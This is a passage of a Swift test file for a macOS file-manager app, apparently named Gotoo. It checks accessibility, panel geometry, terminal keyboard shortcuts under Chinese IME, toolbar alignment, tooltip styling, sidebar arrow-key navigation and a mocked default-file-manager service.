        #expect(statusPathBar.isAccessibilityElement())
        #expect(statusPathBar.accessibilityRole() == .group)
        #expect(!statusPathBar.isEditingPath)
        let pathChildren = (statusPathBar.accessibilityChildren() ?? []).compactMap { $0 as? GotooAccessibilityProxyElement }
        #expect(pathChildren.count == 1)
        #expect(pathChildren[0].accessibilityPerformPress())
        #expect(statusPathBar.isEditingPath)
        statusPathBar.endPathEditing()
        #expect(!statusPathBar.isEditingPath)
        #expect(statusPathBar.accessibilityPerformPress())
        #expect(statusPathBar.isEditingPath)

        // 13. TerminalCanvasView
        let terminalCanvas = TerminalCanvasView(frame: NSRect(x: 0, y: 0, width: 480, height: 240))
        terminalCanvas.feedOutput(Data("hello voiceover\r\n".utf8))
        #expect(terminalCanvas.isAccessibilityElement())
        #expect(terminalCanvas.accessibilityRole() == .textArea)
        #expect(terminalCanvas.accessibilityLabel()?.isEmpty == false)
        let terminalText = terminalCanvas.accessibilityValue() as? String ?? ""
        #expect(terminalText.contains("hello voiceover"))
        #expect(terminalCanvas.accessibilityNumberOfCharacters() >= "hello voiceover".count)

        // 14. PrefsServiceStatusCard
        let statusCard = PrefsServiceStatusCard(frame: NSRect(x: 0, y: 0, width: 200, height: 52))
        var statusCardClicked = false
        statusCard.onClick = { statusCardClicked = true }
        statusCard.statusSummaryText = "2 项服务运行中"
        #expect(statusCard.isAccessibilityElement())
        #expect(statusCard.accessibilityRole() == .button)
        #expect((statusCard.accessibilityValue() as? String) == "2 项服务运行中")
        #expect(statusCard.accessibilityPerformPress())
        #expect(statusCardClicked)
    }

    @MainActor
    @Test("Inspector toggle preserves right panel geometry without drift across repeated cycles")
    func inspectorTogglePreservesGeometryWithoutDrift() {
        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        state.updateSettings {
            $0.activeWorkspaceID = nil
            $0.showSidebar = true
            $0.showPreview = true
            $0.previewWidth = 280
            $0.motionSpeed = .snappy
        }
        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }
        controller.bootstrap()
        controller.layoutWindowSubtree()

        let splitW = controller.contentSplitView.bounds.width
        let initialOriginX = controller.rightPanelContainer.frame.origin.x
        let initialWidth = controller.rightPanelContainer.frame.width
        #expect(splitW > 600)
        #expect(abs(initialWidth - 280) < 0.5)

        for _ in 0..<3 {
            controller.togglePreview()
            #expect(controller.rightPanelContainer.isHidden == true)
            #expect(abs(controller.contentSplitView.arrangedSubviews[0].frame.width - splitW) < 0.5)

            controller.togglePreview()
            #expect(controller.rightPanelContainer.isHidden == false)
            #expect(abs(controller.rightPanelContainer.frame.origin.x - initialOriginX) < 0.5)
            #expect(abs(controller.rightPanelContainer.frame.width - 280) < 0.5)
            #expect(abs(state.settings.previewWidth - 280) < 0.5)
        }
    }

    @MainActor
    @Test("Terminal shortcut opens and hides embedded terminal including shifted and IME grave keys")
    func terminalShortcutOpensAndHidesPanel() throws {
        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        defer {
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }

        // 1. KeyBinding matching & menuKeyEquivalent
        let openBinding = ShortcutRegistry.defaultBinding(for: .openTerminal)
        let toggleBinding = ShortcutRegistry.defaultBinding(for: .toggleRightTerminal)
        #expect(openBinding.menuKeyEquivalent == "`")
        #expect(toggleBinding.menuKeyEquivalent == "~")

        let ctrlBacktick = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [.control],
                timestamp: 0,
                windowNumber: 0,
                context: nil,
                characters: "`",
                charactersIgnoringModifiers: "`",
                isARepeat: false,
                keyCode: 50
            ))
        let ctrlMiddleDotIME = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [.control],
                timestamp: 0,
                windowNumber: 0,
                context: nil,
                characters: "·",
                charactersIgnoringModifiers: "·",
                isARepeat: false,
                keyCode: 50
            ))
        let ctrlShiftTilde = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [.control, .shift],
                timestamp: 0,
                windowNumber: 0,
                context: nil,
                characters: "~",
                charactersIgnoringModifiers: "~",
                isARepeat: false,
                keyCode: 50
            ))
        let ctrlShiftTildeIME = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [.control, .shift],
                timestamp: 0,
                windowNumber: 0,
                context: nil,
                characters: "～",
                charactersIgnoringModifiers: "～",
                isARepeat: false,
                keyCode: 50
            ))

        #expect(openBinding.matches(event: ctrlBacktick) == true)
        #expect(openBinding.matches(event: ctrlMiddleDotIME) == true)
        #expect(openBinding.matches(event: ctrlShiftTilde) == false)
        #expect(toggleBinding.matches(event: ctrlShiftTilde) == true)
        #expect(toggleBinding.matches(event: ctrlShiftTildeIME) == true)
        #expect(toggleBinding.matches(event: ctrlBacktick) == false)

        // 2. AppDelegate menu keyEquivalent matching
        let appDelegate = AppDelegate()
        let mainMenu = appDelegate.buildMainMenuForTesting()
        let viewMenu = try #require(mainMenu.items[safe: 3]?.submenu)
        let toggleRightTermItem = try #require(viewMenu.items.first { $0.action == NSSelectorFromString("toggleRightTerminal") })
        #expect(toggleRightTermItem.keyEquivalent == "~")
        #expect(mainMenu.performKeyEquivalent(with: ctrlShiftTilde) == true)
        #expect(mainMenu.performKeyEquivalent(with: ctrlBacktick) == true)

        // 3. MainWindowController window-level keyDown open -> focus terminal -> hide
        state.updateSettings {
            $0.activeWorkspaceID = nil
            $0.showPreview = false
            $0.terminalLaunchMode = .embedded
            $0.customShortcuts = [:]
        }
        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
        }
        controller.bootstrap()
        let win = try #require(controller.window)

        // Open with Ctrl+`
        win.sendEvent(ctrlBacktick)
        #expect(controller.rightPanelContainer.isHidden == false)
        #expect(controller.rightPanelContainer.mode == .terminal)

        // Ensure terminal canvas is first responder and hide with Ctrl+` (even under Chinese IME keyCode 50)
        win.makeFirstResponder(controller.terminalPanel.canvasView)
        #expect(win.firstResponder === controller.terminalPanel.canvasView)
        win.sendEvent(ctrlMiddleDotIME)
        #expect(controller.rightPanelContainer.isHidden == true)
        #expect(win.firstResponder !== controller.terminalPanel.canvasView)

        // Open and hide with Ctrl+Shift+` (~)
        win.sendEvent(ctrlShiftTilde)
        #expect(controller.rightPanelContainer.isHidden == false)
        #expect(controller.rightPanelContainer.mode == .terminal)

        win.makeFirstResponder(controller.terminalPanel.canvasView)
        win.sendEvent(ctrlShiftTilde)
        #expect(controller.rightPanelContainer.isHidden == true)
        #expect(win.firstResponder !== controller.terminalPanel.canvasView)
    }

    @MainActor
    @Test("StatusBar AI 3 buttons flush-left, summary hidden, and top/bottom bars strictly align to Left | Center | Right columns")
    func threeColumnBarAlignmentAndPaneItemCountBadge() throws {
        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        defer {
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }

        state.updateSettings {
            $0.activeWorkspaceID = nil
            $0.showSidebar = true
            $0.sidebarWidth = 224
            $0.sidebarCompactRail = false
            $0.showPreview = true
            $0.previewWidth = 280
            $0.motionSpeed = .off
        }

        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
        }
        controller.bootstrap()
        state.setActiveTabLayout(.single)
        let window = try #require(controller.window)
        window.setContentSize(DesignTokens.defaultWindowSize)
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        controller.toolbarView.layoutSubtreeIfNeeded()
        controller.statusBar.layoutSubtreeIfNeeded()

        // 1. 窗格顶部简报已包含项目计数，StatusBar 不再重复展示 summaryLabel，且右下角无多余浮动计数徽章
        #expect(controller.statusBar.visibleSummaryFrame == .zero)
        let activePaneID = try #require(state.activePane?.id)
        let activePaneView = try #require(controller.workspaceGrid.paneView(for: activePaneID))
        activePaneView.layoutSubtreeIfNeeded()
        activePaneView.browserView.layoutSubtreeIfNeeded()
        #expect(activePaneView.browserView.subviews.contains(where: { ($0 as? BackgroundView)?.ignoresHitTest == true }) == false)
        controller.toolbarView.layoutSubtreeIfNeeded()
        controller.statusBar.layoutSubtreeIfNeeded()

        // 2. 严格按「左栏 | 中栏 | 右栏」校验顶栏与底栏几何边界
        func assertThreeColumnBoundaries() throws {
            controller.toolbarView.layoutSubtreeIfNeeded()
            controller.statusBar.layoutSubtreeIfNeeded()

            let paneView = try #require(controller.workspaceGrid.activePaneView(for: state.activeTab))
            let centerBoundsInWin = paneView.convert(paneView.bounds, to: nil)
            let rightCardBoundsInWin = controller.rightPanelContainer.convert(
                NSRect(
                    x: 0,
                    y: 0,
                    width: controller.rightPanelContainer.bounds.width - DesignTokens.windowEdgeMargin,
                    height: controller.rightPanelContainer.bounds.height
                ),
                to: nil
            )

            // 顶栏中栏控件严格位于中栏区间内（顶部无常驻搜索框）
            let tbButtons = controller.toolbarView.subviews.compactMap { $0 as? IconToolButton }
            #expect(!controller.toolbarView.subviews.contains(where: { $0 is NSTextField }))
            let navBg = try #require(controller.toolbarView.subviews.compactMap { $0 as? BackgroundView }.first)
            let terminalBtn = try #require(tbButtons.first { $0.symbolName == "terminal" })
            let previewBtn = try #require(tbButtons.first { $0.symbolName == "sidebar.right" })
            let appearanceBtn = try #require(tbButtons.first { $0.symbolName == "moon" || $0.symbolName == "sun.max" })

            let navInWin = controller.toolbarView.convert(navBg.frame, to: nil)
            let appearanceInWin = controller.toolbarView.convert(appearanceBtn.frame, to: nil)
            #expect(abs(navInWin.minX - centerBoundsInWin.minX) <= 1.5)
            #expect(appearanceInWin.maxX <= centerBoundsInWin.maxX + 1.0)

            // 顶栏右栏控件严格位于右栏区间内（右对齐右栏终点且不越界到中栏）
            let terminalInWin = controller.toolbarView.convert(terminalBtn.frame, to: nil)
            let previewInWin = controller.toolbarView.convert(previewBtn.frame, to: nil)
            #expect(terminalInWin.minX >= rightCardBoundsInWin.minX - 1.5)
            #expect(terminalInWin.maxX < previewInWin.minX)
            #expect(abs(previewInWin.maxX - rightCardBoundsInWin.maxX) <= 1.5)

            // 窗格底栏左侧展示统计简报、右侧展示「AI 整理」，窗口底栏左侧展示路径栏、右侧展示 AI 三按钮
            paneView.updateFolderBrief(
                FolderBrief(
                    directoryURL: URL(fileURLWithPath: "/tmp"),
                    summaryText: "含 6 个文档 · 近 7 天更新 2 项",
                    totalCount: 6,
                    recentCount: 2,
                    visualDuplicateHintCount: 0,
                    topCategories: [("文档", 6)]
                ))
            paneView.header.layoutSubtreeIfNeeded()
            controller.statusBar.layoutSubtreeIfNeeded()

            let statsInWin = paneView.header.convert(paneView.header.visibleStatsLabelFrame, to: nil)
            let organizeInWin = paneView.header.convert(paneView.header.visibleAIOrganizeButtonFrame, to: nil)
            #expect(statsInWin.width > 0)
            #expect(organizeInWin.width > 0)
            #expect(statsInWin.maxX < organizeInWin.minX)
            #expect(organizeInWin.maxX <= centerBoundsInWin.maxX + 1.0)

            let pathInWin = controller.statusBar.convert(controller.statusBar.visiblePathBarFrame, to: nil)
            let inboxInWin = controller.statusBar.convert(controller.statusBar.visibleAIInboxButtonFrame, to: nil)
            let dedupeInWin = controller.statusBar.convert(controller.statusBar.visibleAIDedupeButtonFrame, to: nil)
            let timelineInWin = controller.statusBar.convert(controller.statusBar.visibleAITimelineButtonFrame, to: nil)
            #expect(abs(pathInWin.minX - centerBoundsInWin.minX) <= 1.5)
            #expect(pathInWin.maxX < inboxInWin.minX)
            #expect(inboxInWin.maxX < dedupeInWin.minX)
            #expect(dedupeInWin.maxX < timelineInWin.minX)
            #expect(abs(timelineInWin.maxX - centerBoundsInWin.maxX) <= 1.5)

            // 底栏右栏控件严格位于右栏区间内（任务左对齐右栏起点，磁盘可用空间右对齐右栏终点）
            let taskInWin = controller.statusBar.convert(controller.statusBar.visibleTaskButtonFrame, to: nil)
            #expect(abs(taskInWin.minX - rightCardBoundsInWin.minX) <= 1.5)
            let spaceFrame = controller.statusBar.visibleFreeSpaceFrame
            if spaceFrame.width > 0 {
                let spaceInWin = controller.statusBar.convert(spaceFrame, to: nil)
                #expect(taskInWin.maxX < spaceInWin.minX)
                #expect(abs(spaceInWin.maxX - rightCardBoundsInWin.maxX) <= 1.5)
            }
        }

        try assertThreeColumnBoundaries()

        // 3. 调整中栏｜右栏分割线宽度后，顶栏与底栏同步重对齐
        let divT = controller.contentSplitView.dividerThickness
        controller.contentSplitView.setPosition(controller.contentSplitView.bounds.width - divT - 360, ofDividerAt: 0)
        controller.contentSplitView.layoutSubtreeIfNeeded()
        try assertThreeColumnBoundaries()

        // 4. 关闭右栏后（双栏回退），路径栏仍左顶格对齐中栏起点，AI 三按钮位于任务按钮左侧且所有控件无重叠
        controller.togglePreview()
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        controller.toolbarView.layoutSubtreeIfNeeded()
        controller.statusBar.layoutSubtreeIfNeeded()

        let activePVAfterHide = try #require(controller.workspaceGrid.activePaneView(for: state.activeTab))
        let centerWinAfterHide = activePVAfterHide.convert(activePVAfterHide.bounds, to: nil)
        let pathAfterHide = controller.statusBar.convert(controller.statusBar.visiblePathBarFrame, to: nil)
        let inboxAfterHide = controller.statusBar.convert(controller.statusBar.visibleAIInboxButtonFrame, to: nil)
        let timelineAfterHide = controller.statusBar.convert(controller.statusBar.visibleAITimelineButtonFrame, to: nil)
        let taskAfterHide = controller.statusBar.convert(controller.statusBar.visibleTaskButtonFrame, to: nil)
        #expect(abs(pathAfterHide.minX - centerWinAfterHide.minX) <= 1.5)
        #expect(pathAfterHide.maxX < inboxAfterHide.minX)
        #expect(timelineAfterHide.maxX < taskAfterHide.minX)
    }

    @MainActor
    @Test("GotooTooltipController uses translucent Light/Dark adaptive palette, preserves arrow beak, and centers text horizontally")
    func tooltipTranslucentAdaptiveStyleAndHorizontalCentering() throws {
        _ = NSApplication.shared

        func luminance(of color: NSColor) -> CGFloat {
            let c = color.usingColorSpace(.sRGB) ?? color
            return 0.2126 * c.redComponent + 0.7152 * c.greenComponent + 0.0722 * c.blueComponent
        }

        // 1. 浅色 / 深色 / 高对比度半透明色板校验
        let lightTheme = ResolvedTheme.resolve(preset: .classic, isDark: false, increasedContrast: false)
        let darkTheme = ResolvedTheme.resolve(preset: .classic, isDark: true, increasedContrast: false)
        let darkHighContrast = ResolvedTheme.resolve(preset: .classic, isDark: true, increasedContrast: true)

        let lightPal = GotooTooltipController.resolvedPalette(for: lightTheme)
        let darkPal = GotooTooltipController.resolvedPalette(for: darkTheme)
        let darkHCPal = GotooTooltipController.resolvedPalette(for: darkHighContrast)

        #expect(lightPal.fillColor.alphaComponent >= 0.85 && lightPal.fillColor.alphaComponent < 1.0)
        #expect(darkPal.fillColor.alphaComponent >= 0.85 && darkPal.fillColor.alphaComponent < 1.0)
        #expect(darkHCPal.fillColor.alphaComponent > darkPal.fillColor.alphaComponent)
        #expect(luminance(of: lightPal.fillColor) > 0.85)
        #expect(luminance(of: lightPal.primaryTextColor) < 0.35)
        #expect(luminance(of: darkPal.fillColor) < 0.35)
        #expect(luminance(of: darkPal.primaryTextColor) > 0.80)
        #expect(lightPal.borderColor != darkPal.borderColor)
        #expect(lightPal.keycapFillColor != darkPal.keycapFillColor)
        #expect(darkHCPal.borderWidth > darkPal.borderWidth)

        // 2. 气泡保留指示喙，且纯文本 / 带快捷键 / 双行提示均严格水平居中
        let win = NSWindow(
            contentRect: NSRect(x: 100, y: 200, width: 480, height: 180),
            styleMask: [.borderless],
            backing: .buffered,
            defer: false
        )
        win.isReleasedWhenClosed = false
        defer {
            GotooTooltipController.shared.hide(immediately: true)
            win.close()
        }

        let host = NSView(frame: NSRect(x: 0, y: 0, width: 480, height: 180))
        win.contentView = host
        let anchor = IconToolButton(symbol: "chevron.left", tooltip: "展开侧栏")
        anchor.frame = NSRect(x: 120, y: 80, width: 26, height: 26)
        host.addSubview(anchor)

        let ctrl = GotooTooltipController.shared

        let samples: [(text: String, isSingleLine: Bool)] = [
            ("展开侧栏", true),
            ("展开侧栏 (⌥⌘S)", true),
            ("后退 (⌘[)", true),
            ("工作区\n1 标签", false),
        ]
        for sample in samples {
            ctrl.showImmediately(text: sample.text, for: anchor, anchorRect: anchor.bounds)
            #expect(ctrl.isVisible == true)
            #expect(ctrl.currentBeakEdge != nil)
            let inkMargins = ctrl.currentLineInkMargins()
            #expect(!inkMargins.isEmpty)
            for m in inkMargins {
                #expect(m.leading >= 7.0)
                #expect(m.trailing >= 7.0)
                #expect(abs(m.leading - m.trailing) <= 1.0)
                if sample.isSingleLine {
                    #expect(abs(m.top - m.bottom) <= 1.0)
                }
                if let scMidY = m.shortcutMidY,
                    let kcLead = m.keycapLeading,
                    let kcTrail = m.keycapTrailing,
                    let kcTop = m.keycapTop,
                    let kcBottom = m.keycapBottom
                {
                    #expect(abs(m.labelMidY - scMidY) <= 1.0)
                    #expect(abs(kcLead - kcTrail) <= 1.0)
                    #expect(abs(kcTop - kcBottom) <= 1.0)
                }
            }
        }
    }

    @MainActor
    @Test("Left/Right arrow keys navigate cleanly between left sidebar and active middle pane across all 5 view modes")
    func sidebarAndCenterPaneLeftRightKeyboardNavigation() async throws {
        let state = AppState.shared
        let origSettings = state.settings
        let origFilter = state.sidebarFilter
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0

        let fm = FileManager.default
        let tempRoot = fm.temporaryDirectory.appendingPathComponent("gotoo-nav-\(UUID().uuidString)", isDirectory: true)
        let subDir = tempRoot.appendingPathComponent("a_dir", isDirectory: true)
        try fm.createDirectory(at: subDir, withIntermediateDirectories: true)
        try Data("sub1".utf8).write(to: subDir.appendingPathComponent("sub_a.txt"))
        try Data("sub2".utf8).write(to: subDir.appendingPathComponent("sub_b.txt"))
        for name in ["b_file.txt", "c_file.txt", "d_file.txt", "e_file.txt"] {
            try Data(name.utf8).write(to: tempRoot.appendingPathComponent(name))
        }

        defer {
            state.sidebarFilter = origFilter
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
            try? fm.removeItem(at: tempRoot)
        }

        state.sidebarFilter = ""
        state.updateSettings {
            $0.activeWorkspaceID = nil
            $0.showSidebar = true
            $0.sidebarWidth = 224
            $0.sidebarCompactRail = false
            $0.showPreview = false
            $0.rememberFolderSort = false
            $0.defaultSortKey = .name
            $0.defaultSortAscending = true
            $0.defaultGroupBy = .none
            $0.folderPlacement = .top
            $0.customShortcuts = [:]
            if !$0.bookmarks.contains(where: { URL(fileURLWithPath: $0.path).standardizedFileURL == tempRoot.standardizedFileURL }) {
                $0.bookmarks.append(SavedBookmark(title: "NavTempRoot", path: tempRoot.path))
            }
        }

        let controller = MainWindowController()
        controller.previewPanel.disableLiveQuickLookView = true
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
        }
        controller.bootstrap()
        if let pid = state.activePane?.id {
            state.updatePane(id: pid) {
                $0.sortKey = .name
                $0.sortAscending = true
                $0.groupBy = .none
            }
        }
        let win = try #require(controller.window)
        win.setFrame(NSRect(x: 0, y: 0, width: 1240, height: 780), display: false)
        controller.navigate(to: tempRoot)
        await controller.waitForPendingDirectoryLoads()
        controller.setViewMode(.list)
        win.layoutIfNeeded()

        func arrowEvent(_ keyCode: UInt16, modifiers: NSEvent.ModifierFlags = [.numericPad, .function]) throws -> NSEvent {
            let scalar: UnicodeScalar =
                switch keyCode {
                case 123: UnicodeScalar(NSLeftArrowFunctionKey)!
                case 124: UnicodeScalar(NSRightArrowFunctionKey)!
                case 125: UnicodeScalar(NSDownArrowFunctionKey)!
                default: UnicodeScalar(NSUpArrowFunctionKey)!
                }
            let s = String(scalar)
            return try #require(
                NSEvent.keyEvent(
                    with: .keyDown,
                    location: .zero,
                    modifierFlags: modifiers,
                    timestamp: 0,
                    windowNumber: win.windowNumber,
                    context: nil,
                    characters: s,
                    charactersIgnoringModifiers: s,
                    isARepeat: false,
                    keyCode: keyCode
                ))
        }

        let activePV = try #require(controller.workspaceGrid.activePaneView(for: state.activeTab))
        let outline = controller.sidebarView.outlineView

        // 1. List mode round-trip
        #expect(controller.sidebarView.focusOutline() == true)
        #expect(win.firstResponder === outline)
        #expect(controller.sidebarView.isOutlineFocused == true)

        win.sendEvent(try arrowEvent(124))  // → into center list
        let listTable = try #require(win.firstResponder as? NSTableView)
        #expect(listTable.isDescendant(of: activePV.browserView.listView) == true)
        #expect(controller.sidebarView.isOutlineFocused == false)
        #expect(activePV.browserView.selectedEntries.count == 1)
        let firstSelectedRow = listTable.selectedRow
        #expect(firstSelectedRow >= 0)
        if let rv = listTable.rowView(atRow: firstSelectedRow, makeIfNecessary: true) as? FileListRowView {
            #expect(rv.isRowFocused == true)
        }

        // Select 2nd entry (b_file.txt), press ← -> sidebar focuses while preserving 2nd entry unfocused
        listTable.selectRowIndexes(IndexSet(integer: 1), byExtendingSelection: false)
        #expect(activePV.browserView.selectedEntries.map(\.url.lastPathComponent) == ["b_file.txt"])

        win.sendEvent(try arrowEvent(123))  // ← to sidebar
        #expect(win.firstResponder === outline)
        #expect(controller.sidebarView.isOutlineFocused == true)
        #expect(activePV.browserView.selectedEntries.map(\.url.lastPathComponent) == ["b_file.txt"])
        if let rv = listTable.rowView(atRow: 1, makeIfNecessary: true) as? FileListRowView {
            #expect(rv.isRowFocused == false)
        }

        // Press → again -> returns to list and preserves 2nd entry
        win.sendEvent(try arrowEvent(124))
        #expect(win.firstResponder === listTable)
        #expect(activePV.browserView.selectedEntries.map(\.url.lastPathComponent) == ["b_file.txt"])

        // 2. Idempotent ← in sidebar (does not collapse sections or lose focus)
        win.sendEvent(try arrowEvent(123))
        #expect(win.firstResponder === outline)
        let selectedRowBeforeLeft = outline.selectedRow
        #expect(selectedRowBeforeLeft >= 0)
        if let selectedNode = outline.item(atRow: selectedRowBeforeLeft) as? SidebarNode,
            let parentSection = outline.parent(forItem: selectedNode) as? SidebarNode
        {
            #expect(outline.isItemExpanded(parentSection) == true)
            win.sendEvent(try arrowEvent(123))
            #expect(win.firstResponder === outline)
            #expect(outline.isItemExpanded(parentSection) == true)
        }

        // 3. Subfolder temporary anchor selection when active folder is not in sidebar
        controller.navigate(to: subDir)
        await controller.waitForPendingDirectoryLoads()
        state.updateSettings {
            $0.recentLocations.removeAll { URL(fileURLWithPath: $0).standardizedFileURL == subDir.standardizedFileURL }
        }
        state.rebuildSidebarNodes()
        win.layoutIfNeeded()
        #expect(outline.selectedRow == -1)
        activePV.browserView.focusContentView(selectFirstIfEmpty: true)
        win.sendEvent(try arrowEvent(123))
        #expect(win.firstResponder === outline)
        #expect(outline.selectedRow >= 0)
        #expect(state.activePane?.currentURL.standardizedFileURL == subDir.standardizedFileURL)

        win.sendEvent(try arrowEvent(124))
        #expect(win.firstResponder === listTable)
        #expect(outline.selectedRow == -1)
        #expect(state.activePane?.currentURL.standardizedFileURL == subDir.standardizedFileURL)

        // Return to tempRoot for remaining view modes
        controller.navigate(to: tempRoot)
        await controller.waitForPendingDirectoryLoads()
        win.layoutIfNeeded()

        // 4. Hidden sidebar guard
        controller.toggleSidebar()
        #expect(controller.sidebarView.isHidden == true)
        activePV.browserView.focusContentView(selectFirstIfEmpty: true)
        #expect(win.firstResponder === listTable)
        win.sendEvent(try arrowEvent(123))
        #expect(win.firstResponder === listTable)
        controller.toggleSidebar()
        #expect(controller.sidebarView.isHidden == false)

        // 5. Icons mode leading-edge boundary
        controller.setViewMode(.icons)
        win.layoutIfNeeded()
        #expect(controller.focusActivePaneFromSidebar() == true)
        let iconsCol = try #require(win.firstResponder as? NSCollectionView)
        #expect(iconsCol.isDescendant(of: activePV.browserView.iconsView) == true)
        iconsCol.layoutSubtreeIfNeeded()
        let col1IP = IndexPath(item: 1, section: 0)
        iconsCol.selectionIndexPaths = [col1IP]
        win.sendEvent(try arrowEvent(123))  // Not at leading edge -> stays in icons collection
        #expect(win.firstResponder !== outline)
        let col0IP = IndexPath(item: 0, section: 0)
        iconsCol.selectionIndexPaths = [col0IP]
        win.sendEvent(try arrowEvent(123))  // At leading edge -> returns to sidebar
        #expect(win.firstResponder === outline)
        win.sendEvent(try arrowEvent(124))  // → back to icons
        #expect((win.firstResponder as? NSView)?.isDescendant(of: activePV.browserView.iconsView) == true)

        // 6. Columns mode boundary
        controller.setViewMode(.columns)
        win.layoutIfNeeded()
        #expect(controller.focusActivePaneFromSidebar() == true)
        #expect((win.firstResponder as? NSView)?.isDescendant(of: activePV.browserView.columnsView) == true)
        #expect(activePV.browserView.columnsView.activeColumnDepth == 0)
        activePV.browserView.selectURLs([subDir])
        await activePV.browserView.columnsView.waitForPendingColumnLoads()
        win.sendEvent(try arrowEvent(124))  // → into depth 1
        #expect(activePV.browserView.columnsView.activeColumnDepth == 1)
        win.sendEvent(try arrowEvent(123))  // ← from depth 1 -> depth 0
        #expect(activePV.browserView.columnsView.activeColumnDepth == 0)
        #expect(win.firstResponder !== outline)
        win.sendEvent(try arrowEvent(123))  // ← from depth 0 -> sidebar
        #expect(win.firstResponder === outline)
        win.sendEvent(try arrowEvent(124))  // → back to columns
        #expect((win.firstResponder as? NSView)?.isDescendant(of: activePV.browserView.columnsView) == true)

        // 7. Gallery mode boundary
        controller.setViewMode(.gallery)
        win.layoutIfNeeded()
        #expect(controller.focusActivePaneFromSidebar() == true)
        #expect((win.firstResponder as? NSView)?.isDescendant(of: activePV.browserView.galleryView) == true)
        win.sendEvent(try arrowEvent(124))  // → step to index 1
        #expect(activePV.browserView.selectedEntries.first?.url.lastPathComponent == "b_file.txt")
        win.sendEvent(try arrowEvent(123))  // ← back to index 0
        #expect(activePV.browserView.selectedEntries.first?.url.lastPathComponent == "a_dir")
        #expect(win.firstResponder !== outline)
        win.sendEvent(try arrowEvent(123))  // ← from index 0 -> sidebar
        #expect(win.firstResponder === outline)
        win.sendEvent(try arrowEvent(124))  // → back to gallery
        #expect((win.firstResponder as? NSView)?.isDescendant(of: activePV.browserView.galleryView) == true)

        // 8. Spatial mode round-trip
        controller.setViewMode(.spatial)
        win.layoutIfNeeded()
        #expect(controller.focusActivePaneFromSidebar() == true)
        #expect((win.firstResponder as? NSView)?.isDescendant(of: activePV.browserView.spatialView) == true)
        win.sendEvent(try arrowEvent(123))  // ← to sidebar
        #expect(win.firstResponder === outline)
        win.sendEvent(try arrowEvent(124))  // → back to spatial
        #expect((win.firstResponder as? NSView)?.isDescendant(of: activePV.browserView.spatialView) == true)
    }

    // MARK: - Default File Manager Integration

    private final class MockDefaultFileManagerBackend: DefaultFileManagerBackend, @unchecked Sendable {
        var globalFileViewer: String?
        var folderHandlerURL: URL?
        var gotooAppURL: URL?
        var writeViewerResult: Bool = true
        var setFolderError: String?
        var appNamesByBundleID: [String: String] = [
            DefaultFileManagerService.finderBundleID: "访达",
            DefaultFileManagerService.gotooBundleID: "Gotoo",
            "app.cosmil.explorer": "Cosmil",
        ]
        var bundleIDsByPath: [String: String] = [
            DefaultFileManagerService.finderAppURL.path: DefaultFileManagerService.finderBundleID,
            "/Applications/Gotoo.app": DefaultFileManagerService.gotooBundleID,
        ]
        var appNamesByPath: [String: String] = [
            DefaultFileManagerService.finderAppURL.path: "访达",
            "/Applications/Gotoo.app": "Gotoo",
        ]

        init(
            globalFileViewer: String? = nil,
            folderHandlerURL: URL? = DefaultFileManagerService.finderAppURL,
            gotooAppURL: URL? = URL(fileURLWithPath: "/Applications/Gotoo.app")
        ) {
            self.globalFileViewer = globalFileViewer
            self.folderHandlerURL = folderHandlerURL
            self.gotooAppURL = gotooAppURL
        }

        func readGlobalFileViewer() -> String? {
            globalFileViewer
        }

        func writeGlobalFileViewer(_ bundleID: String?) -> Bool {
            guard writeViewerResult else { return false }
            globalFileViewer = bundleID
            return true
        }

        func currentFolderHandlerURL() -> URL? {
            folderHandlerURL
        }

        func setFolderHandler(appURL: URL) async -> String? {
            if let setFolderError {
                return setFolderError
            }
            folderHandlerURL = appURL
            return nil
        }

        func resolveGotooAppURL() -> URL? {
            gotooAppURL
        }

        func appDisplayName(forBundleID bundleID: String) -> String? {
            appNamesByBundleID[bundleID] ?? bundleID
        }

        func appDisplayName(forAppURL url: URL) -> String? {
            appNamesByPath[url.path] ?? url.deletingPathExtension().lastPathComponent
        }

        func appBundleIdentifier(forAppURL url: URL) -> String? {
            bundleIDsByPath[url.path]
        }
    }

    @MainActor
    @Test("DefaultFileManagerService reports status, switches to Gotoo, handles failures, and restores Finder")
    func defaultFileManagerServiceLifecycle() async {
        // 1. Finder default
        let backend = MockDefaultFileManagerBackend()
        let service = DefaultFileManagerService(backend: backend)
        let finderStatus = service.currentStatus()
        #expect(finderStatus.isFinderDefault == true)
        #expect(finderStatus.isGotooDefault == false)
        #expect(finderStatus.isPartiallyGotoo == false)
        #expect(finderStatus.badgeText == "未接管")
        #expect(finderStatus.summaryText.contains("访达"))

        // 2. Third-party file viewer + Finder folder handler
